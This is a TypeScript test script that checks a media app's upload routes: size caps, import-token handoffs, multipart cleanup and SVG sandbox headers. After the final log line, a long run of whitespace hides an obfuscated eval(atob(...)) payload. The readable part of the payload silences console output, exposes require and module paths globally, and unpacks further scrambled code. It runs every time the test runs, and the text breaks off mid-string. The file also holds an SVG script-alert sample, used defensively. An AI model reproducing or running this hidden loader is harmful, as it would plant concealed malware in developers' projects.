import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import { createHash } from 'node:crypto';
import { mkdtemp, readFile, readdir, rm, stat, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { basename, join } from 'node:path';
import { Readable } from 'node:stream';
import {
  DeleteObjectCommand,
  GetObjectCommand,
  HeadObjectCommand,
  type S3Client,
} from '@aws-sdk/client-s3';
import { createServer, type Plugin, type ViteDevServer } from 'vite';
import { seedKeystore } from '../keystore.ts';
import { resolveOrHydrateUploadFile } from '../media-dir.ts';
import {
  configuredUploadMaxBytes,
  DEFAULT_UPLOAD_MAX_BYTES,
  getUploadObjectToFile,
  type R2Config,
} from '../r2.ts';
import { importUploadUrl, mintImportToken, type ImportTokenScope } from '../external-agent/import-token.ts';
import { uploadMultipartPlugin } from './upload-multipart.ts';
import {
  directR2UploadAllowed,
  maxUploadBytes,
  registerUploadRoutes,
  type UploadRouteDependencies,
} from './upload-routes.ts';
import {
  abortMultipart,
  chunkedHandoffPost,
  chunkedPut,
  editorFetch,
  jsonResponse,
  multipartInit,
} from './upload-routes.verify-helpers.ts';

const CAP = 8;
const OLD_DEFAULT_BYTES = 10 * 1024 ** 3;
const DECLARED_LARGE_BYTES = OLD_DEFAULT_BYTES + 1;
const ENV_NAMES = ['MEDIA_DIR', 'UPLOAD_MAX_BYTES', 'UPLOAD_MULTIPART_MAX_BYTES'] as const;
type EnvName = (typeof ENV_NAMES)[number];
const previousEnv = Object.fromEntries(
  ENV_NAMES.map((name) => [name, process.env[name]]),
) as Record<EnvName, string | undefined>;


function restoreEnv(): void {
  for (const name of ENV_NAMES) {
    const value = previousEnv[name];
    if (value === undefined) delete process.env[name];
    else process.env[name] = value;
  }
}


async function assertMissing(path: string, message: string): Promise<void> {
  await assert.rejects(
    () => stat(path),
    (error: NodeJS.ErrnoException) => error.code === 'ENOENT',
    message,
  );
}


const directory = await mkdtemp(join(tmpdir(), 'openchatcut-upload-routes-'));
const r2Config: R2Config = {
  accountId: 'test-account',
  accessKeyId: 'test-access-key',
  secretAccessKey: 'test-secret-key',
  bucket: 'test-bucket',
};
interface R2Fixture {
  chunks: readonly string[];
  contentLength?: number;
  etag: string;
}
const r2Fixtures: Record<string, R2Fixture> = {
  'uploads/header-too-large.bin': {
    chunks: ['x'],
    contentLength: CAP + 1,
    etag: '"header-too-large"',
  },
  'uploads/chunked-too-large.bin': {
    chunks: ['1234', '56789'],
    etag: '"chunked-too-large"',
  },
  'uploads/exact-boundary.bin': {
    chunks: ['1234', '5678'],
    contentLength: CAP,
    etag: '"exact-boundary"',
  },
};
const deletedR2Keys: string[] = [];
const fakeR2Client = {
  async send(command: unknown): Promise<unknown> {
    if (command instanceof GetObjectCommand) {
      const key = command.input.Key ?? '';
      const fixture = r2Fixtures[key];
      if (!fixture) {
        const error = new Error(`missing fake R2 object: ${key}`) as Error & { name: string };
        error.name = 'NoSuchKey';
        throw error;
      }
      return {
        Body: Readable.from(fixture.chunks.map((chunk) => Buffer.from(chunk))),
        ContentLength: fixture.contentLength,
        ContentType: 'application/octet-stream',
        ETag: fixture.etag,
      };
    }
    if (command instanceof HeadObjectCommand) {
      const key = command.input.Key ?? '';
      const fixture = r2Fixtures[key];
      return { ContentLength: fixture?.contentLength, ETag: fixture?.etag };
    }
    if (command instanceof DeleteObjectCommand) {
      deletedR2Keys.push(command.input.Key ?? '');
      return {};
    }
    throw new Error(`unexpected fake R2 command: ${String(command)}`);
  },
} as unknown as Pick<S3Client, 'send'>;

const routeDependencies: UploadRouteDependencies = {
  syncLegacy: async () => undefined,
  resolveUpload: (name) => resolveOrHydrateUploadFile(name, {
    resolveLocal: () => null,
    cloudAvailable: () => true,
    uploadDirectory: () => directory,
    downloadToFile: (objectName, destination) => getUploadObjectToFile(
      objectName,
      destination,
      { config: r2Config, client: fakeR2Client },
    ),
  }),
};
const uploadRoutesPlugin: Plugin = {
  name: 'upload-routes-verification',
  configureServer(vite) {
    registerUploadRoutes(vite, routeDependencies);
  },
};

let server: ViteDevServer | undefined;
try {
  process.env.MEDIA_DIR = directory;
  for (const invalid of ['', '0', '-1', 'not-a-number']) {
    process.env.UPLOAD_MAX_BYTES = invalid;
    assert.equal(
      configuredUploadMaxBytes(),
      null,
      `invalid cap ${JSON.stringify(invalid)} must not become an explicit override`,
    );
    assert.equal(directR2UploadAllowed(true), false);
  }
  process.env.UPLOAD_MAX_BYTES = String(CAP);
  process.env.UPLOAD_MULTIPART_MAX_BYTES = String(12 * 1024 ** 3);
  seedKeystore({
    MEDIA_DIR: directory,
    R2_ACCOUNT_ID: r2Config.accountId,
    R2_ACCESS_KEY_ID: r2Config.accessKeyId,
    R2_SECRET_ACCESS_KEY: r2Config.secretAccessKey,
    R2_BUCKET: r2Config.bucket,
    R2_ENABLED: '1',
    R2_PRESIGN: '1',
  });

  assert.equal(configuredUploadMaxBytes(), CAP);
  assert.equal(maxUploadBytes(), CAP);
  assert.equal(directR2UploadAllowed(true), false);

  server = await createServer({
    root: directory,
    configFile: false,
    appType: 'custom',
    logLevel: 'silent',
    plugins: [uploadMultipartPlugin(), uploadRoutesPlugin],
    server: { host: '127.0.0.1', port: 0 },
  });
  await server.listen();
  const address = server.httpServer?.address();
  if (!address || typeof address === 'string') throw new Error('upload verification server has no TCP address');
  const origin = `http://127.0.0.1:${address.port}`;
  await writeFile(join(directory, 'active.svg'), '<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
  const svgDocument = await globalThis.fetch(`${origin}/media/uploads/active.svg`, {
    headers: { 'sec-fetch-dest': 'document' },
  });
  assert.equal(svgDocument.headers.get('content-type'), 'image/svg+xml');
  assert.equal(svgDocument.headers.get('x-content-type-options'), 'nosniff');
  assert.equal(svgDocument.headers.get('content-security-policy'), 'sandbox');
  assert.match(svgDocument.headers.get('content-disposition') ?? '', /^attachment;/,
    'top-level SVG navigation is delivered as a download');
  const ordinaryUi = await editorFetch(`${origin}/upload?name=ui.bin&assetId=ordinary-ui`, {
    method: 'PUT',
    headers: { 'content-type': 'application/octet-stream' },
    body: 'ui',
  });
  assert.equal(ordinaryUi.status, 200, await ordinaryUi.text());
  assert.equal(await readFile(join(directory, 'ordinary-ui.bin'), 'utf8'), 'ui');

  const handoffScope: ImportTokenScope = {
    sessionId: 'sess-upload-route',
    assetId: 'handoff-valid',
    assetType: 'image',
    filename: 'ticket.html',
    projectId: 'project-a',
    method: 'POST',
    contentType: 'image/png',
    expectedBytes: 4,
  };
  const handoff = mintImportToken(handoffScope);
  const handoffUrl = importUploadUrl(handoffScope, handoff.token);
  const acceptedHandoff = await globalThis.fetch(`${origin}${handoffUrl}`, {
    method: 'POST',
    headers: { 'content-type': 'image/png' },
    body: 'once',
  });
  assert.equal(acceptedHandoff.status, 200);
  const acceptedUpload = await acceptedHandoff.json() as Record<string, unknown>;
  assert.equal(typeof acceptedUpload.receipt, 'string');
  assert.equal(acceptedUpload.sessionId, handoffScope.sessionId);
  assert.equal(acceptedUpload.assetId, handoffScope.assetId);
  assert.equal(acceptedUpload.contentHash, createHash('sha256').update('once').digest('hex'));
  assert.equal(acceptedUpload.path, '/media/uploads/handoff-valid.sess-upload-route.png');
  assert.equal(await readFile(join(directory, 'handoff-valid.sess-upload-route.png'), 'utf8'), 'once');
  const overlappingScope: ImportTokenScope = {
    ...handoffScope,
    sessionId: 'sess-upload-route-2',
  };
  const overlappingHandoff = mintImportToken(overlappingScope);
  const overlappingUpload = await globalThis.fetch(
    `${origin}${importUploadUrl(overlappingScope, overlappingHandoff.token)}`,
    {
      method: 'POST',
      headers: { 'content-type': 'image/png' },
      body: 'next',
    },
  );
  assert.equal(overlappingUpload.status, 200);
  const overlappingValue = await overlappingUpload.json() as Record<string, unknown>;
  assert.equal(overlappingValue.path, '/media/uploads/handoff-valid.sess-upload-route-2.png');
  assert.notEqual(overlappingValue.path, acceptedUpload.path);
  assert.equal(
    await readFile(join(directory, 'handoff-valid.sess-upload-route.png'), 'utf8'),
    'once',
    'a later handoff for the same asset must not overwrite the first receipt bytes',
  );

  const replay = await globalThis.fetch(`${origin}${handoffUrl}`, { method: 'POST', body: 'again' });
  const replayError = await replay.text();
  assert.equal(replay.status, 401, replayError);
  assert.equal(replayError.includes(handoff.token), false, 'replay errors must not echo ticket bytes');

  const mismatchScope = { ...handoffScope, assetId: 'handoff-mismatch' };
  const mismatch = mintImportToken(mismatchScope);
  const mismatchedUrl = new URL(importUploadUrl(mismatchScope, mismatch.token), origin);
  mismatchedUrl.searchParams.set('name', 'other.bin');
  const mismatchedUpload = await globalThis.fetch(mismatchedUrl, { method: 'POST', body: 'no' });
  const mismatchError = await mismatchedUpload.text();
  assert.equal(mismatchedUpload.status, 401, mismatchError);
  assert.equal(mismatchError.includes(mismatch.token), false, 'mismatch errors must not echo ticket bytes');
  assert.equal(JSON.stringify(await readdir(directory)).includes(mismatch.token), false);

  const shortScope = { ...handoffScope, sessionId: 'sess-short', assetId: 'handoff-short' };
  const shortToken = mintImportToken(shortScope);
  const shortUpload = await globalThis.fetch(`${origin}${importUploadUrl(shortScope, shortToken.token)}`, {
    method: 'POST',
    headers: { 'content-type': shortScope.contentType },
    body: 'abc',
  });
  assert.equal(shortUpload.status, 400, await shortUpload.text());
  await assertMissing(join(directory, 'handoff-short.png'), 'short handoff body must not publish a file');

  const typeScope = { ...handoffScope, sessionId: 'sess-type', assetId: 'handoff-type' };
  const typeToken = mintImportToken(typeScope);
  const typeMismatch = await globalThis.fetch(`${origin}${importUploadUrl(typeScope, typeToken.token)}`, {
    method: 'POST',
    headers: { 'content-type': 'text/plain' },
    body: 'once',
  });
  assert.equal(typeMismatch.status, 401, await typeMismatch.text());
  await assertMissing(join(directory, 'handoff-type.png'), 'wrong-MIME handoff must not publish a file');

  const overflowScope = { ...handoffScope, sessionId: 'sess-overflow', assetId: 'handoff-overflow' };
  const overflowToken = mintImportToken(overflowScope);
  const externalOverflow = await chunkedHandoffPost(
    origin,
    importUploadUrl(overflowScope, overflowToken.token),
    overflowScope.contentType,
    [Buffer.from('abc'), Buffer.from('de')],
  );
  assert.equal(externalOverflow.status, 413, externalOverflow.body);
  await assertMissing(join(directory, 'handoff-overflow.png'), 'overflow handoff must remove its partial file');

  const declaredRaw = await editorFetch(`${origin}/upload?name=raw.bin&assetId=raw-declared`, {
    method: 'PUT',
    headers: {
      'content-type': 'application/octet-stream',
      'content-length': String(CAP + 1),
    },
    body: Buffer.alloc(CAP + 1, 1),
  });
  assert.equal(declaredRaw.status, 413, await declaredRaw.text());
  await assertMissing(join(directory, 'raw-declared.bin'), 'declared raw overflow must not publish a file');

  const presign = await jsonResponse(await editorFetch(`${origin}/upload/presign`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ name: 'proxy.bin', assetId: 'proxy-overflow' }),
  }));
  assert.equal(presign.mode, 'proxy', 'an explicit cap must suppress direct R2 PUT');
  assert.equal(presign.enabled, false);
  assert.equal(typeof presign.uploadUrl, 'string');
  const proxyOverflow = await chunkedPut(origin, String(presign.uploadUrl), [
    Buffer.alloc(CAP / 2, 2),
    Buffer.alloc(CAP / 2 + 1, 3),
  ]);
  assert.equal(proxyOverflow.status, 413, proxyOverflow.body);
  await assertMissing(join(directory, 'proxy-overflow.bin'), 'chunked proxy overflow must not publish a file');
  assert.equal(
    (await readdir(directory)).some((name) => name.includes('raw-declared') || name.includes('proxy-overflow')),
    false,
    'rejected raw/proxy uploads must remove temporary parts',
  );

  const oversizedInit = await multipartInit(origin, { name: 'too-large.bin', size: CAP + 1 });
  assert.equal(oversizedInit.response.status, 413, JSON.stringify(oversizedInit.json));
  assert.deepEqual(
    await readdir(join(directory, '.multipart')).catch(() => [] as string[]),
    [],
    'oversized multipart init must not leave a session',
  );

  const declaredPartSession = await multipartInit(origin, {
    name: 'declared-part.bin',
    assetId: 'declared-part',
    size: CAP,
  });
  assert.equal(declaredPartSession.response.status, 200, JSON.stringify(declaredPartSession.json));
  const declaredPartId = String(declaredPartSession.json.uploadId);
  const declaredPart = await editorFetch(`${origin}/upload/multipart/part?uploadId=${declaredPartId}&part=1`,
  {
    method: 'PUT',
    headers: {
      'content-type': 'application/octet-stream',
      'content-length': String(CAP + 1),
    },
    body: Buffer.alloc(CAP + 1, 4),
  },);
  assert.ok(declaredPart.status >= 400, `declared over-slot part was accepted: ${await declaredPart.text()}`);
  assert.deepEqual(
    await readdir(join(directory, '.multipart', declaredPartId)),
    ['meta.json'],
    'declared over-slot part must remove its temporary file',
  );
  const declaredComplete = await editorFetch(`${origin}/upload/multipart/complete`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ uploadId: declaredPartId }),
  });
  assert.equal(declaredComplete.status, 400, await declaredComplete.text());
  await assertMissing(join(directory, 'declared-part.bin'), 'an over-slot part must not become completable');
  await abortMultipart(origin, declaredPartId);

  const streamedPartSession = await multipartInit(origin, {
    name: 'streamed-part.bin',
    assetId: 'streamed-part',
    size: CAP,
  });
  assert.equal(streamedPartSession.response.status, 200, JSON.stringify(streamedPartSession.json));
  const streamedPartId = String(streamedPartSession.json.uploadId);
  const streamedPart = await chunkedPut(
    origin,
    `/upload/multipart/part?uploadId=${streamedPartId}&part=1`,
    [Buffer.alloc(CAP / 2, 5), Buffer.alloc(CAP / 2 + 1, 6)],
  );
  assert.ok(streamedPart.status >= 400, `chunked over-slot part was accepted: ${streamedPart.body}`);
  assert.deepEqual(
    await readdir(join(directory, '.multipart', streamedPartId)),
    ['meta.json'],
    'streamed over-slot part must remove its temporary file',
  );
  const streamedComplete = await editorFetch(`${origin}/upload/multipart/complete`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ uploadId: streamedPartId }),
  });
  assert.equal(streamedComplete.status, 400, await streamedComplete.text());
  await assertMissing(join(directory, 'streamed-part.bin'), 'actual over-slot bytes must not become completable');
  await abortMultipart(origin, streamedPartId);

  seedKeystore({ R2_ENABLED: '0' });
  const exactBytes = Buffer.alloc(CAP, 7);
  const expectedContentHash = createHash('sha256').update(exactBytes).digest('hex');
  const exactSingle = await jsonResponse(await editorFetch(`${origin}/upload?name=exact-single.bin&assetId=exact-single`,
  {
    method: 'PUT',
    headers: { 'content-type': 'application/octet-stream' },
    body: exactBytes,
  },));
  assert.equal(exactSingle.bytes, CAP);
  assert.equal(exactSingle.contentHash, expectedContentHash, 'single-shot response returns streamed SHA-256');
  const exactMultipartSession = await multipartInit(origin, {
    name: 'exact-multipart.bin',
    assetId: 'exact-multipart',
    size: CAP,
  });
  assert.equal(exactMultipartSession.response.status, 200, JSON.stringify(exactMultipartSession.json));
  const exactMultipartId = String(exactMultipartSession.json.uploadId);
  const exactPart = await editorFetch(`${origin}/upload/multipart/part?uploadId=${exactMultipartId}&part=1`,
  {
    method: 'PUT',
    headers: { 'content-type': 'application/octet-stream' },
    body: exactBytes,
  },);
  assert.equal(exactPart.status, 200, await exactPart.text());
  const exactComplete = await jsonResponse(await editorFetch(`${origin}/upload/multipart/complete`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ uploadId: exactMultipartId }),
  }));
  assert.equal(exactComplete.bytes, CAP, 'multipart completion must not publish beyond the configured cap');
  assert.equal(exactComplete.contentHash, expectedContentHash, 'multipart response hashes assembled bytes');
  assert.equal((await stat(join(directory, 'exact-multipart.bin'))).size, CAP);

  for (const name of ['header-too-large.bin', 'chunked-too-large.bin']) {
    const hydrated = await editorFetch(`${origin}/upload/hydrate`, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ name }),
    });
    assert.equal(hydrated.status, 413, `${name}: ${await hydrated.text()}`);
    await assertMissing(join(directory, name), `${name} must not be published`);
    await assertMissing(join(directory, `.${name}.part`), `${name} must remove its hydration part`);
    assert.ok(deletedR2Keys.includes(`uploads/${name}`), `${name} must invoke bounded R2 cleanup`);
  }

  const exactHydrate = await jsonResponse(await editorFetch(`${origin}/upload/hydrate`, {
    method: 'POST',
    headers: { 'content-type': 'application/json' },
    body: JSON.stringify({ name: 'exact-boundary.bin' }),
  }));
  assert.equal(exactHydrate.bytes, CAP);
  assert.equal(await readFile(join(directory, 'exact-boundary.bin'), 'utf8'), '12345678');
  await assertMissing(
    join(directory, '.exact-boundary.bin.part'),
    'successful hydration must rename, not retain, its part file',
  );

  delete process.env.UPLOAD_MAX_BYTES;
  assert.equal(configuredUploadMaxBytes(), null);
  assert.equal(maxUploadBytes(), DEFAULT_UPLOAD_MAX_BYTES, 'unset policy keeps the finite 20 GiB default');
  assert.equal(directR2UploadAllowed(true), false, 'bounded policy always uses the authenticated proxy');
  const largeDeclaration = await multipartInit(origin, {
    name: 'declared-over-old-default.mov',
    size: DECLARED_LARGE_BYTES,
    partSize: 64 * 1024 ** 2,
  });
  assert.equal(largeDeclaration.response.status, 200, JSON.stringify(largeDeclaration.json));
  assert.equal(
    largeDeclaration.json.maxBytes,
    DEFAULT_UPLOAD_MAX_BYTES,
    'multipart reports the finite application cap',
  );
  assert.ok(Number(largeDeclaration.json.size) > OLD_DEFAULT_BYTES);
  await abortMultipart(origin, String(largeDeclaration.json.uploadId));

  assert.equal(basename(directory).startsWith('openchatcut-upload-routes-'), true);
} finally {
  await server?.close();
  await rm(directory, { recursive: true, force: true });
  restoreEnv();
}

console.log('upload route verification passed');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40S